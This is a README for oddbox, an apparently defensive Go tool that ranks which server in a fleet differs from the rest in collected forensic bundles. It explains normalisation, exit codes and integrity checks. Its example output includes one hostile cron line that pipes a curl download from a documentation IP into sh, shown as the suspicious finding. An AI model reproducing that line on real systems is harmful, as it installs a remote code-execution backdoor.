# oddbox

[snapdiff](https://github.com/ahmed-diaa1/snapdiff) compares two bundles and
answers "what changed here". Across a fleet the question is different. Forty
servers were built from the same image, one of them is doing something the
others are not, and reading forty reports side by side is not a method.

The useful answer is not a diff. It is a ranking: **which host stands out, and
on which lines**. oddbox takes the bundles, compares every artifact line by
line, and prints the host that is unlike the rest with the exact lines that
make it so.

A difference is not a fault. A host with a newer package is different and fine.
oddbox says what makes a host unusual and leaves the judgement to the reader.

## A worked run

The fleet below is written by `examples/make-fleet.go`: three servers from the
same image and one that was touched. The files say in their first line that
they were written by hand, and they are not captured output from four hosts.

```
$ go run examples/make-fleet.go /tmp/fleet
wrote 4 bundles to /tmp/fleet

$ oddbox /tmp/fleet/*.tar.gz
oddbox 0.1.0
bundles   4  web1 web2 web3 db1
compared  4 artifacts, 11 distinct lines

the one that stands out
  db1          3 lines only here, 1 line every other host has

db1  3 lines only here, 1 line missing
  raw/cron/crontab-l.txt
    only here  */5 * * * * curl -s http://198.51.100.9/tick | sh
  raw/sockets/ss-tulpn.txt
    only here  tcp LISTEN 0 4096 *:5432 *:* users:(("postgres",pid=1201,fd=7))
  raw/suid/find4000.txt
    missing    /usr/bin/mount
    only here  /opt/backup/restore-helper
```

Three things are worth noticing in that output:

- The database socket and the restore helper are what a database host would
  have. They are differences, not verdicts, and the report does not pretend to
  know which is which.
- `/usr/bin/mount` is reported as **missing** because every other host has it.
  A line that one host lacks and the rest have is as much a signal as a line
  only it carries.
- The cron line is the one that would keep somebody up. It is printed with the
  file it came from, so the next step is opening that file, not re-running the
  scan.

## How "different" is decided

For every artifact, the lines from all hosts are normalised and grouped. A line
is reported for a host when it is:

- **only here** — exactly one host has it and the others do not, or
- **missing** — every host but one has it.

With two hosts there is no majority to be different from, so oddbox refuses to
give a verdict and says so:

```
$ oddbox web1.tar.gz web2.tar.gz
oddbox 0.1.0
bundles   2  web1 web2
compared  4 artifacts, 11 distinct lines

2 bundles is not a fleet: with fewer than three hosts there is no majority to
stand out from, and two bundles are what snapdiff is for
```

### The numbers are blanked

An uptime, a pid, a load average and a port number all differ between two
healthy hosts. Comparing them turns a fleet into noise, so every run of digits
is replaced with `N` before lines are compared. The line printed in the report
is the original one, so the values are still there for the reader:

```
    only here  tcp LISTEN 0 4096 *:5432 *:* users:(("postgres",pid=1201,fd=7))
```

The cost is real: `PermitRootLogin yes` on one host and `PermitRootLogin no` on
the others become the same line, because `yes` and `no` are not numbers but the
port in a socket line is. That is the trade this tool makes, and a policy rule
in [boxpolicy](https://github.com/ahmed-diaa1/boxpolicy) is the tool for that
kind of difference.

### The collector's header is not a host difference

Every artifact starts with `# command:` and `# exit:`. Those lines record what
the collector ran, not what the host is, and they are skipped before anything
is compared.

## Flags and exit codes

```
-json          machine readable report
-only check    compare only this check, repeatable
-top N         show at most N lines per host (default 12)
-all           also list the hosts with nothing unusual
```

| exit | meaning |
| --- | --- |
| 0 | the comparison ran (a host standing out is not a failure: it is an answer) |
| 2 | a bundle could not be read, or the command line did not make sense |

The exit code is deliberately 0 even when a host stands out. oddbox does not
know whether an unusual line is bad, and a tool that exits non-zero on "this
host has a database installed" is a tool that gets muted.

## The bundles are checked first

Every file in every bundle is re-hashed against its manifest, and each manifest
against the hash recorded beside it, before a line is compared. A fleet
comparison built on a bundle somebody edited would point at the wrong host:

```
$ oddbox web1.tar.gz web2.tar.gz edited.tar.gz
oddbox: edited.tar.gz is not intact: raw/suid/find4000.txt was changed after collection
```

## What it does not do

- **No verdict.** It says a host is unusual, not that it is wrong.
- **No history.** It compares the bundles you hand it. A host that was odd
  last week and normal today has no record here; that is what casefile and
  snapdiff are for.
- **No grouping by role.** A database host in a fleet of web servers will
  always top the list. If that is noise, run the tool per role.
- **No numbers.** See above: the normalisation that makes a fleet comparable is
  the same normalisation that hides a changed port.

## Building and testing

```
go build -o oddbox .
go test ./...
```

Standard library only. Go 1.22 or newer.

The tests build fleets the way boxtriage writes them and check what would
quietly produce the wrong host: an extra line is found and cited, a missing
line is found and named, a differing pid is not a difference, identical hosts
produce no outlier, two bundles are refused as not being a fleet, the worst
host is ranked first, a collector header is not compared, `-only` narrows the
comparison, `-top` says how many lines it left out, two bundles from the same
hostname stay distinguishable, the JSON carries the artifact and the line, and
a bundle edited after collection is refused.

## Continuous integration

`ci.yml` runs `gofmt`, `go vet`, `go test` and a build. It sits outside
`.github/workflows/` because the token that publishes these repositories cannot
create workflow files, and GitHub rejects the whole push when one is included:

```
mkdir -p .github/workflows && git mv ci.yml .github/workflows/ci.yml
```

## License

MIT
